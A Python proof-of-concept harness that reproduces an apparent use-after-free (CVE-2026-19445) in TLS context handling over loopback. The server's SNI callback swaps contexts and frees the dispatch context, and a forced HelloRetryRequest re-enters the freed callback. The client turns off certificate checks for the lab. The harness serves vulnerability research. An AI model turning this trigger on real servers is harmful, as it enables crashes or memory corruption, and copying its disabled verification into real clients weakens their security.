#!/usr/bin/env python3
"""Loopback-only TLS wire variant of the CVE-2026-19445 lab harness.

A real client and server SSLObject exchange bytes over an IPv4 loopback
socket (127.0.0.1, ephemeral port).  The server's SNI callback swaps the
socket context and drops the last reference to the dispatch context; a
secp384r1-only server forces a TLS 1.3 HelloRetryRequest, so OpenSSL consults
the original SSL_CTX callback on the second ClientHello.  No external address
is contacted and no port is exposed beyond this process.
"""

import argparse
import gc
import os
import queue
import socket
import ssl
import sys
import threading
import weakref

HERE = os.path.dirname(os.path.abspath(__file__))
CERT = os.path.join(HERE, "cert.pem")
KEY = os.path.join(HERE, "key.pem")
RETAINED = []


def server_main(port_q, args, result):
    listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    listener.bind(("127.0.0.1", 0))
    listener.listen(1)
    port_q.put(listener.getsockname()[1])
    conn, _ = listener.accept()
    leaf = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    leaf.load_cert_chain(CERT, KEY)
    calls = []

    def make_server():
        dispatch = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        dispatch.load_cert_chain(CERT, KEY)
        if not args.no_hrr:
            dispatch.set_ecdh_curve("secp384r1")

        def sni_cb(sslobj, server_name, ctx):
            calls.append(server_name)
            sslobj.context = leaf

        dispatch.sni_callback = sni_cb
        wrapped = dispatch.wrap_socket(conn, server_side=True,
                                       do_handshake_on_connect=False)
        if args.retain:
            RETAINED.append(dispatch)
        return wrapped, weakref.ref(dispatch)

    server, dispatch_ref = make_server()
    gc.collect()
    result["dispatch_dead"] = dispatch_ref() is None
    try:
        server.do_handshake()
        result["ok"] = True
        result["cipher"] = server.cipher()[0]
    except (ssl.SSLError, OSError) as exc:
        result["error"] = repr(exc)
    result["sni_calls"] = len(calls)
    result["dispatch_dead_after"] = dispatch_ref() is None
    result["context_is_leaf"] = server.context is leaf
    print(f"SERVER_DISPATCH_DEAD_BEFORE_HANDSHAKE={result['dispatch_dead']}",
          flush=True)
    print(f"SERVER_SNI_CALLS={result['sni_calls']}", flush=True)
    print(f"SERVER_DISPATCH_DEAD_AFTER={result['dispatch_dead_after']}",
          flush=True)
    print(f"SERVER_CONTEXT_IS_LEAF={result['context_is_leaf']}", flush=True)
    print("SERVER_HANDSHAKE_OK=" + str(result.get("ok", False)), flush=True)
    if "error" in result:
        print("SERVER_ERROR=" + result["error"], flush=True)
    server.close()
    listener.close()


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--label", default="wire")
    p.add_argument("--retain", action="store_true")
    p.add_argument("--no-hrr", action="store_true")
    args = p.parse_args()
    port_q = queue.Queue()
    result = {}
    thread = threading.Thread(target=server_main, args=(port_q, args, result),
                              daemon=True)
    thread.start()
    port = port_q.get(timeout=10)
    print(f"LABEL={args.label}", flush=True)
    print(f"LOOPBACK_PORT={port}", flush=True)
    client_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    client_ctx.check_hostname = False
    client_ctx.verify_mode = ssl.CERT_NONE
    try:
        with socket.create_connection(("127.0.0.1", port), timeout=10) as raw:
            client = client_ctx.wrap_socket(raw, server_hostname="localhost",
                                            do_handshake_on_connect=False)
            client.do_handshake()
            print(f"CLIENT_CIPHER={client.cipher()[0]}", flush=True)
            print("CLIENT_HANDSHAKE_OK=True", flush=True)
            client.close()
    except (ssl.SSLError, OSError) as exc:
        print("CLIENT_ERROR=" + repr(exc), flush=True)
    thread.join(timeout=10)
    return 0


if __name__ == "__main__":
    sys.exit(main())
